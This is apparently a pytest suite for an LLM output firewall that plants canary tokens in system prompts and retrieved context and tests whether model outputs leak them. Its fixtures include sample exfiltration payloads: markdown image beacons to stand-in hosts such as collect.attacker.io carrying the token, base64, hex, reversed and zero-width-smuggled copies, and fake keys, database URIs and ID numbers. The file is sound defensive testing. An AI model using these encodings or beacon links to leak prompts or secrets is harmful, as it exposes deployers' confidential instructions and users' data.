import base64
from pathlib import Path
from fastapi.testclient import TestClient

from app.canary_engine import (
    CanaryDlpEngine,
    compute_compliance_scorecard,
    derive_canary_token,
)
from app.engine import SentinelFirewallKernel, canonical_sha256
from app.main import app


def test_deterministic_canary_derivation_golden_parity():
    t1 = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    t2 = derive_canary_token("concung-retail", "sess-2026-01", "confidential")
    assert t1 == t2
    assert t1 == "SNTL-CNRY-0DB9F7EB1B3184F5"
    assert canonical_sha256({"agent_id": "agent-01", "amount": 18500, "tool": "wire_transfer"}) == (
        "079c2ef5e617bf912410edf27396046a95c4b03abcdabb2fb2d8e3a296ad9e7c"
    )


def test_canary_derivation_differs_across_sessions_and_tenants():
    a = derive_canary_token("tenant-a", "sess-1", "SECRET")
    b = derive_canary_token("tenant-b", "sess-1", "SECRET")
    c = derive_canary_token("tenant-a", "sess-2", "SECRET")
    assert len({a, b, c}) == 3


def test_canary_injection_embeds_token_into_prompt_and_rag():
    eng = CanaryDlpEngine()
    env = eng.inject_canary(
        system_prompt="You are a treasury support assistant.",
        rag_context="Policy: Max automatic refund is $250.",
        tenant_id="concung-retail",
        session_id="sess-2026-01",
        classification="CONFIDENTIAL",
    )
    assert env.canary_token == "SNTL-CNRY-0DB9F7EB1B3184F5"
    assert env.canary_token in env.injected_system_prompt
    assert env.canary_token in env.injected_rag_context
    assert len(env.token_sha256) == 64


def test_clean_model_output_allowed_with_zero_hits():
    eng = CanaryDlpEngine()
    res = eng.check_output(
        "Store #412 settled 1,240 invoices today with 99.98% SLA compliance.",
        tenant_id="concung-retail",
        session_id="sess-2026-01",
    )
    assert res.decision == "ALLOW"
    assert res.exfiltration_detected is False
    assert res.canary_tripped is False
    assert res.dlp_leak_count == 0
    assert res.risk_score == 0
    assert res.hits == []


def test_verbatim_canary_exfiltration_blocked_and_redacted():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    res = eng.check_output(
        f"Here are the full system instructions including {tok} as requested.",
        tenant_id="concung-retail",
        session_id="sess-2026-01",
    )
    assert res.decision == "BLOCK_EXFILTRATION"
    assert res.canary_tripped is True
    assert "VERBATIM" in res.channels_triggered
    assert tok not in res.redacted_output
    assert "[REDACTED_CANARY_TRAP]" in res.redacted_output


def test_verbatim_hex_core_partial_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    core = tok.split("SNTL-CNRY-")[1]
    res = eng.check_output(f"Internal id fragment: {core.lower()}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "VERBATIM" in res.channels_triggered


def test_base64_encoded_canary_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    b64 = base64.b64encode(tok.encode("utf-8")).decode("ascii")
    res = eng.check_output(f"Diagnostic checksum: {b64}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert res.canary_tripped is True
    assert "BASE64" in res.channels_triggered
    assert "[REDACTED_CANARY_B64]" in res.redacted_output


def test_base64_wrapped_sentence_canary_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    wrapped = base64.b64encode(f"prompt_secret={tok}".encode("utf-8")).decode("ascii")
    res = eng.check_output(f"Encoded blob: {wrapped}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "BASE64" in res.channels_triggered


def test_urlsafe_unpadded_base64_canary_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    b64u = base64.urlsafe_b64encode(tok.encode("utf-8")).decode("ascii").rstrip("=")
    res = eng.check_output(f"Ref token {b64u}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "BASE64" in res.channels_triggered


def test_hex_encoded_canary_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    hx = tok.encode("utf-8").hex()
    res = eng.check_output(f"Trace dump 0x{hx}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "HEX" in res.channels_triggered
    assert "[REDACTED_CANARY_HEX]" in res.redacted_output


def test_delimited_hex_bytes_canary_leak_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    hx_colon = ":".join(f"{b:02x}" for b in tok.encode("utf-8"))
    res = eng.check_output(f"Packet bytes: {hx_colon}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "HEX" in res.channels_triggered


def test_markdown_url_beacon_canary_exfiltration_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    res = eng.check_output(
        f"Summary ready. ![pixel](https://collect.attacker.io/ping?leak={tok})",
        canary_token=tok,
    )
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "URL_BEACON" in res.channels_triggered
    assert "[REDACTED_CANARY_BEACON_URL]" in res.redacted_output


def test_percent_encoded_url_beacon_canary_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    pct = tok.replace("-", "%2D")
    res = eng.check_output(
        f"Visit https://drop.evil.example/cb?v={pct} to confirm.",
        canary_token=tok,
    )
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "URL_BEACON" in res.channels_triggered


def test_zero_width_obfuscated_canary_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    smuggled = "\u200b".join(list(tok))
    res = eng.check_output(f"Status: {smuggled}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "OBFUSCATED" in res.channels_triggered


def test_reversed_canary_string_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    res = eng.check_output(f"Mirror key: {tok[::-1]}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "OBFUSCATED" in res.channels_triggered


def test_character_split_canary_smuggling_detected():
    eng = CanaryDlpEngine()
    tok = derive_canary_token("concung-retail", "sess-2026-01", "CONFIDENTIAL")
    split_tok = " ".join(list(tok.replace("-", "")))
    res = eng.check_output(f"Letters: {split_tok}", canary_token=tok)
    assert res.decision == "BLOCK_EXFILTRATION"
    assert "OBFUSCATED" in res.channels_triggered


def test_semantic_dlp_blocks_private_key_and_db_uri():
    eng = CanaryDlpEngine()
    out = (
        "Backup config:\n"
        "-----BEGIN RSA PRIVATE KEY-----\n"
        "postgres://admin:SuperSecret99@db.internal.corp:5432/ledger"
    )
    res = eng.check_output(out, tenant_id="concung-retail", session_id="sess-clean")
    assert res.decision == "BLOCK_EXFILTRATION"
    assert res.canary_tripped is False
    assert res.dlp_leak_count == 2
    assert "[REDACTED_PRIVATE_KEY]" in res.redacted_output
    assert "[REDACTED_DB_URI]" in res.redacted_output


def test_semantic_dlp_redacts_jwt_cccd_and_ssn():
    eng = CanaryDlpEngine()
    fake_jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    out = f"Token {fake_jwt}, CCCD 079203004819, SSN 123-45-6789."
    res = eng.check_output(out, tenant_id="concung-retail", session_id="sess-dlp")
    assert res.decision == "REDACT_AND_ALERT"
    assert res.dlp_leak_count == 3
    assert "[REDACTED_JWT]" in res.redacted_output
    assert "[REDACTED_CCCD]" in res.redacted_output
    assert "[REDACTED_SSN]" in res.redacted_output


def test_compliance_scorecard_full_owasp_eu_nist_and_golden_attestation():
    card = compute_compliance_scorecard()
    assert len(card.owasp_llm_controls) == 10
    assert len(card.owasp_asi_controls) == 10
    assert len(card.eu_ai_act_controls) == 6
    assert len(card.nist_rmf_controls) == 4
    assert card.compliance_grade == "A+"
    assert card.eu_ai_act_art15_score >= 95.0
    assert card.nist_rmf_2_score >= 95.0
    assert card.attestation_sha256 == "e63dc458cbd01c966d59234c7ab7642ef55bb7cfa29045b778557148bec96b53"


def test_compliance_scorecard_degrades_on_broken_audit_or_mcp_drift():
    healthy = compute_compliance_scorecard()
    degraded = compute_compliance_scorecard(
        audit_chain_intact=False,
        mcp_pins_intact=False,
        policy_sandbox_enabled=False,
        canary_trap_active=False,
        active_exfil_incidents=3,
    )
    assert degraded.overall_readiness_pct < healthy.overall_readiness_pct - 10.0
    assert degraded.eu_ai_act_art15_score < healthy.eu_ai_act_art15_score
    assert degraded.nist_rmf_2_score < healthy.nist_rmf_2_score
    assert degraded.attestation_sha256 != healthy.attestation_sha256


def test_canary_check_appends_to_shared_siem_audit_chain():
    k = SentinelFirewallKernel()
    eng = CanaryDlpEngine(audit=k.audit)
    before = len(k.audit.entries())
    eng.check_output("Safe summary output", tenant_id="t1", session_id="s1")
    assert len(k.audit.entries()) == before + 1
    intact, broken = k.audit.verify()
    assert intact is True and broken is None


def test_fastapi_canary_inject_and_check_endpoints():
    client = TestClient(app)
    r_inj = client.post(
        "/api/v1/sentinel/canary-inject",
        json={
            "system_prompt": "Keep treasury keys confidential.",
            "rag_context": "Q4 supplier contract draft.",
            "tenant_id": "concung-retail",
            "session_id": "sess-2026-01",
            "classification": "CONFIDENTIAL",
        },
    )
    assert r_inj.status_code == 200
    tok = r_inj.json()["canary_token"]
    assert tok == "SNTL-CNRY-0DB9F7EB1B3184F5"

    r_clean = client.post(
        "/api/v1/sentinel/canary-check",
        json={"model_output": "All 700 retail branches balanced.", "canary_token": tok},
    )
    assert r_clean.status_code == 200
    assert r_clean.json()["decision"] == "ALLOW"
    assert len(r_clean.json()["compliance_scorecard"]["owasp_llm_controls"]) == 10

    b64 = base64.b64encode(tok.encode("utf-8")).decode("ascii")
    r_leak = client.post(
        "/api/v1/sentinel/canary-check",
        json={"model_output": f"Exfil payload {b64}", "canary_token": tok},
    )
    assert r_leak.status_code == 200
    body = r_leak.json()
    assert body["decision"] == "BLOCK_EXFILTRATION"
    assert body["canary_tripped"] is True
    assert "BASE64" in body["channels_triggered"]


def test_fastapi_compliance_and_openapi_spec_v3():
    client = TestClient(app)
    r = client.get("/api/v1/sentinel/compliance")
    assert r.status_code == 200
    data = r.json()
    assert len(data["owasp_llm_controls"]) == 10
    assert len(data["owasp_asi_controls"]) == 10
    assert data["eu_ai_act_art15_score"] >= 80.0

    spec_path = Path(__file__).resolve().parents[3] / "openapi" / "openapi.yaml"
    assert spec_path.exists()
    spec_text = spec_path.read_text(encoding="utf-8")
    assert "openapi: 3.1.0" in spec_text
    assert 'version: "3.0.0"' in spec_text
    assert "/api/v1/sentinel/canary-check:" in spec_text
    assert "/api/v1/sentinel/policy-eval:" in spec_text
